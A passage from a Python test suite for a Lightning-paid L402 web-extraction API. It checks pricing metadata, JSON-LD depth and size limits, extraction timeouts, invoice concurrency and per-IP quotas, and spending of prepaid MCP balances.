            "llms_audit": 30,
            "attestation_diff": 20,
            "fact_verify": 25,
            "llms_generate": 40,
            "site_map_extract": 60,
            "price_watch": 30,
            "workflow": 20,
            "table_extract": 20,
        }
        assert manifest["payment"]["prepaid"]["hero_bundle"] == hero
        assert "BIP-0173 Bech32 checksum" in manifest["payment"]["automatic_payment"]

        card = client.get("/.well-known/mcp/server-card.json").json()
        assert card["version"] == "1.3.0"
        assert card["authentication"]["paid_endpoints_require_l402"] is True
        assert card["pricing"]["prices_sats"] == expected_prices
        assert card["pricing"]["prepaid_topup"]["hero_bundle"] == hero
        assert client.head("/.well-known/mcp/server-card.json").status_code == 200
        assert client.head("/mcp.json").status_code == 200
        assert client.head("/.mcp.json").status_code == 200

        topup_info = client.get("/v1/topup").json()
        assert topup_info["amounts_sats"] == [5000, 500, 100]
        assert topup_info["recommended_sats"] == 5000
        assert topup_info["hero_bundle"] == hero
        assert topup_info["topup_page"] == f"{PUBLIC_BASE}/topup"

        about = client.get("/about").json()
        assert about["version"] == "1.3.0"
        assert about["prices_sats"] == expected_prices
        assert about["prepaid_topup"] == hero
        assert about["prices_note"] == "Prices stay fixed in sats per endpoint (5 to 75 sats); see prices_sats."
        assert about["public_stats"]["total_sats"] == 5000
        assert about["contact"] == "https://github.com/satsforge-labs/satsforge-l402-api/issues"
        for path in ("/about", "/economics", "/terms", "/privacy", "/legal"):
            head = client.head(path)
            assert head.status_code == 200 and head.content == b""

        economics = client.get("/economics").json()
        assert economics["current_monthly_cost_eur"] == 0.0
        assert economics["cost_model"]["current_hosting"]["monthly_eur"] == 0.0
        assert economics["cost_model"]["domain"]["annual_eur_range"] == [10.0, 15.0]
        assert economics["cost_model"]["vps"]["monthly_eur_range"] == [3.0, 6.0]
        assert economics["cash_rule"]["go_threshold_eur"] == 15.0
        assert "EUR 15.00 net revenue" in economics["cash_rule"]["go_rule"]
        assert ">= EUR 10.00" in economics["cash_rule"]["recurring_cost_rule"]
        assert "12 months of cash coverage" in economics["cash_rule"]["annual_contract_rule"]
        assert economics["goal_purpose"] == report["goal_purpose"]
        assert economics["funnel"]["today"]["revenue_sats"] == 5000
        assert economics["public_stats"]["total_sats"] == 5000
        assert economics["contact"] == "https://github.com/satsforge-labs/satsforge-l402-api/issues"

        terms = client.get("/terms").json()
        privacy = client.get("/privacy").json()
        legal = client.get("/legal").json()
        for document in (terms, privacy, legal):
            assert document["version"] == "1.3.0"
            assert document["contact"] == "https://github.com/satsforge-labs/satsforge-l402-api/issues"
        assert "5,000" in json.dumps(terms) and "5000" in json.dumps(terms)
        assert "5, 10, 15, 20 and 35" in json.dumps(terms)
        assert "no tracking cookie" in privacy["summary"].lower() or "no tracking" in json.dumps(privacy).lower()
        assert "not stored permanently" in json.dumps(privacy)
        assert "24" in json.dumps(privacy) and "1 hour" in json.dumps(privacy)
        assert "HTTP 2xx" in json.dumps(legal) and "refunded in sats" in json.dumps(legal)

        llms = client.get("/llms.txt").text
        assert "Version: 1.3.0" in llms
        assert "5,000 sats becomes 5,500 sats" in llms and "1,100 metadata calls" in llms
        assert "157 JS-renders" in llms
        assert "100 and 500 sats for a quick start" in llms
        assert f"{PUBLIC_BASE}/topup" in llms and f"{PUBLIC_BASE}/economics" in llms and f"{PUBLIC_BASE}/terms" in llms
        import re as _re
        llms_prices = {
            path: int(price)
            for path, price in _re.findall(r"### POST (/v1/[a-z/-]+) - (\d+) sats", llms)
        }
        assert llms_prices == expected_prices
        assert "POST /v1/clean-markdown" in llms and "HTTP 402 / L402" in llms

        openapi = client.get("/openapi.json").json()
        assert openapi["info"]["version"] == "1.3.0"
        assert "L402" in openapi["components"]["securitySchemes"]
        for path, price in expected_prices.items():
            operation = openapi["paths"][path]["post"]
            assert operation["x-price-sats"] == price
            assert operation["security"] == [{"L402": []}]
            assert "402" in operation["responses"]
        topup_operation = openapi["paths"]["/v1/topup"]["post"]
        assert topup_operation["x-topup-amounts-sats"] == [5000, 500, 100]
        assert topup_operation["x-recommended-topup-sats"] == 5000
        assert topup_operation["security"] == [{"L402": []}]

        html = client.get("/topup").text
        assert hero["summary"] in html.replace("&quot;", '"')
        assert "1,100 metadata calls (5 sats)" in html and "157 JS-renders (35 sats)" in html


def test_v113_json_ld_depth_size_and_extraction_bounds(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def nested(depth: int) -> str:
        return '{"a":' * depth + "1" + "}" * depth

    allowed_32 = extract_metadata(
        f'<html><head><script type="application/ld+json">{nested(32)}</script></head></html>',
        "https://example.com/",
    )
    assert allowed_32["json_ld"] and allowed_32["json_ld"][0]["a"] is not None
    rejected_33 = extract_metadata(
        f'<html><head><script type="application/ld+json">{nested(33)}</script></head></html>',
        "https://example.com/",
    )
    assert rejected_33["json_ld"] is None
    oversized = extract_metadata(
        '<html><head><script type="application/ld+json">{"@type":"Thing","pad":"'
        + "x" * 260_000
        + '"}</script></head></html>',
        "https://example.com/",
    )
    assert oversized["json_ld"] == []
    deeply_nested = extract_metadata(
        '<html><head><script type="application/ld+json">' + "[" * 1500 + "]" * 1500 + "</script></head></html>",
        "https://example.com/",
    )
    assert deeply_nested["json_ld"] is None

    # API-level deep JSON-LD never becomes HTTP 500 and the free call is still billed as 200.
    settings = make_free_settings(tmp_path / "api", free_calls_per_window=1)
    html = '<html><head><script type="application/ld+json">' + nested(40) + "</script></head><body><p>ok</p></body></html>"
    app = make_app(settings, fetcher=FakeFetcher(html=html), auditor=FakeAuditor())
    with TestClient(app) as client:
        response = client.post("/v1/extract-metadata", json={"url": "https://example.com/"})
        assert response.status_code == 200, response.text
        assert response.json()["json_ld"] is None

    from app import extraction

    with pytest.raises(ValueError, match="parsing limit"):
        extraction._check_html_size("a" * 1_500_001)
    extraction._check_html_size("a" * 1_500_000)

    # Timed-out extraction returns a bounded error and replaces hung workers.
    async def timeout_case() -> None:
        original_timeout = extraction.EXTRACTION_TIMEOUT_SECONDS
        monkeypatch.setattr(extraction, "EXTRACTION_TIMEOUT_SECONDS", 0.2)
        started = time.monotonic()
        try:
            with pytest.raises(extraction.ExtractionTimeoutError):
                await extraction._run(time.sleep, 5)
            assert time.monotonic() - started < 2.5
            assert extraction._pool is None
            monkeypatch.setattr(extraction, "EXTRACTION_TIMEOUT_SECONDS", original_timeout)
            result = await extraction.run_clean_markdown(
                "<html><body><h1>Recovered</h1><p>Fresh pool works.</p></body></html>", "https://example.com/"
            )
            assert "Recovered" in result["markdown"]
        finally:
            monkeypatch.setattr(extraction, "EXTRACTION_TIMEOUT_SECONDS", original_timeout)
            extraction.shutdown_extraction_pool()

    asyncio.run(timeout_case())


async def test_v113_nwc_make_invoice_concurrency_is_bounded_to_two() -> None:
    active = 0
    max_active = 0

    class FakeNwc:
        async def make_invoice(self, request: Any) -> Any:
            nonlocal active, max_active
            active += 1
            max_active = max(max_active, active)
            try:
                await asyncio.sleep(0.05)
                return SimpleNamespace(payment_hash="cd" * 32, invoice="lnbc150n1valid", expires_at=None)
            finally:
                active -= 1

        def client(self) -> Any:
            class _Client:
                async def shutdown(self) -> None:
                    return None
            return _Client()

    class FakeSdk:
        NostrWalletConnectUri = SimpleNamespace(parse=lambda url: url)
        NostrWalletConnectBuilder = lambda uri: SimpleNamespace(build=lambda: FakeNwc())
        MakeInvoiceRequest = staticmethod(lambda **kwargs: SimpleNamespace(**kwargs))

    backend = AlbyNwcBackend("nostr+walletconnect://dummy", sdk=FakeSdk)
    results = await asyncio.gather(
        *[backend.create_invoice(amount_sats=5, memo="x", expiry_seconds=300) for _ in range(6)]
    )
    assert len(results) == 6 and all(item.payment_hash == "cd" * 32 for item in results)
    assert max_active == 2


def test_v113_pending_invoice_counts_are_per_ip_and_same_key_single_flight(tmp_path: Path) -> None:
    # Two different client networks: IP A's slow invoice creation must never block IP B's quota.
    # Addresses inside one /24 share a bucket since v1.1.5, so use distinct networks here.
    settings = make_settings(
        tmp_path / "two-ips",
        free_calls_per_window=0,
        max_open_invoices_per_ip=1,
        max_invoices_per_ip_per_hour=10,
        max_invoices_global_per_hour=10,
    )

    class GatedLightning(FakeLightningBackend):
        def __init__(self) -> None:
            super().__init__()
            self.calls = 0
            self.first_started: asyncio.Event | None = None
            self.release_first: asyncio.Event | None = None

        async def create_invoice(self, *, amount_sats: int, memo: str, expiry_seconds: int) -> Invoice:
            self.calls += 1
            call_number = self.calls
            if call_number == 1:
                assert self.first_started is not None and self.release_first is not None
                self.first_started.set()
                await self.release_first.wait()
            return await super().create_invoice(amount_sats=amount_sats, memo=memo, expiry_seconds=expiry_seconds)

    backend = GatedLightning()
    app = make_app(settings, lightning_backend=backend, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app):
        pass

    async def scenario() -> None:
        backend.first_started = asyncio.Event()
        backend.release_first = asyncio.Event()
        transport_a = httpx.ASGITransport(app=app, client=("203.0.113.10", 1111))
        transport_b = httpx.ASGITransport(app=app, client=("198.51.100.20", 2222))
        async with httpx.AsyncClient(transport=transport_a, base_url=PUBLIC_BASE) as client_a:
            async with httpx.AsyncClient(transport=transport_b, base_url=PUBLIC_BASE) as client_b:
                slow = asyncio.create_task(client_a.post("/v1/extract-metadata", json={"url": "https://example.com/a"}))
                await asyncio.wait_for(backend.first_started.wait(), timeout=2.0)
                fast = await client_b.post("/v1/extract-metadata", json={"url": "https://example.com/b"})
                assert fast.status_code == 402, fast.text
                assert backend.calls == 2
                backend.release_first.set()
                first = await slow
                assert first.status_code == 402, first.text
                assert backend.calls == 2

    asyncio.run(scenario())

    # Same IP, endpoint and amount: concurrent first requests share one invoice and macaroon.
    same_settings = make_settings(
        tmp_path / "same-key",
        free_calls_per_window=0,
        max_open_invoices_per_ip=3,
        max_invoices_per_ip_per_hour=10,
        max_invoices_global_per_hour=10,
    )
    same_backend = GatedLightning()
    same_app = make_app(same_settings, lightning_backend=same_backend, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(same_app):
        pass

    async def same_key_scenario() -> None:
        same_backend.first_started = asyncio.Event()
        same_backend.release_first = asyncio.Event()
        transport = httpx.ASGITransport(app=same_app, client=("203.0.113.30", 3333))
        async with httpx.AsyncClient(transport=transport, base_url=PUBLIC_BASE) as client:
            headers = {"Idempotency-Key": "same-key"}
            task_one = asyncio.create_task(
                client.post("/v1/clean-markdown", json={"url": "https://example.com/a"}, headers=headers)
            )
            await asyncio.wait_for(same_backend.first_started.wait(), timeout=2.0)
            task_two = asyncio.create_task(
                client.post("/v1/clean-markdown", json={"url": "https://example.com/b"}, headers=headers)
            )
            await asyncio.sleep(0.1)
            same_backend.release_first.set()
            first, second = await asyncio.gather(task_one, task_two)
        assert first.status_code == 402 and second.status_code == 402
        assert same_backend.calls == 1 and len(same_backend.invoices) == 1
        assert first.json()["macaroon"] == second.json()["macaroon"]
        assert first.json()["invoice"] == second.json()["invoice"]

    asyncio.run(same_key_scenario())


async def test_v113_prepaid_mcp_authorization_spends_balance_without_free_tier(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    settings = make_settings(tmp_path, free_calls_per_window=5)
    backend = FakeLightningBackend()
    app = make_app(settings, lightning_backend=backend, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/topup", {"amount_sats": 5000})
        activated = client.post(
            "/v1/topup",
            json={"amount_sats": 5000},
            headers=auth_headers(challenge),
        )
        assert activated.status_code == 200
        token = f"L402 {challenge['macaroon']}:{challenge['demo_preimage']}"
        page = client.get("/topup").text
        assert "L402_MCP_AUTHORIZATION: authValue" in page
        assert "Recommended bundle: 5,000 sats becomes 5,500 sats credited (+10% bonus) and pays for" in page
        assert "gives 5,000 sats" not in page

    monkeypatch.setenv("L402_MCP_AUTHORIZATION", token)
    transport = httpx.ASGITransport(app=app)
    prepaid_client = mcp_server.L402Client(
        base_url=PUBLIC_BASE,
        transport=transport,
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
    )
    result = await prepaid_client.post_paid("/v1/clean-markdown", {"url": "https://example.com/article"})
    assert result["content_trust_marker"] == "[UNTRUSTED EXTERNAL CONTENT]"
    assert result["untrusted_content"]["url"] == "https://example.com/article"
    assert app.state.store.total_sats == 5000
    assert db_rows(tmp_path, "SELECT COUNT(*) AS n FROM free_calls") == [{"n": 0}]
    assert db_rows(tmp_path, "SELECT balance_sats FROM prepaid_macaroons") == [{"balance_sats": 5490}]

    with pytest.raises(ValueError):
        mcp_server.L402Client(base_url=PUBLIC_BASE, prepaid_authorization="not-a-token")
    with pytest.raises(ValueError):
        mcp_server.L402Client(base_url=PUBLIC_BASE, prepaid_authorization="L402 mac:zzzz")

    monkeypatch.setenv("L402_MCP_AUTHORIZATION", f"L402 invalid-macaroon:{challenge['demo_preimage']}")
    rejected_client = mcp_server.L402Client(
        base_url=PUBLIC_BASE, transport=transport, demo_preimage="", nwc_url="", max_price_sats=100
    )
    with pytest.raises(mcp_server.PaymentRequiredError, match="Prepaid L402 token was not accepted"):
        await rejected_client.post_paid("/v1/clean-markdown", {"url": "https://example.com/article"})


_AGENT_ERROR_FIELDS = {"agent_instruction", "fault_source", "charged_sats", "retryable", "working_example"}


def _strip_agent_fields(body):
    if not isinstance(body, dict):
        return body
    return {key: value for key, value in body.items() if key not in _AGENT_ERROR_FIELDS}
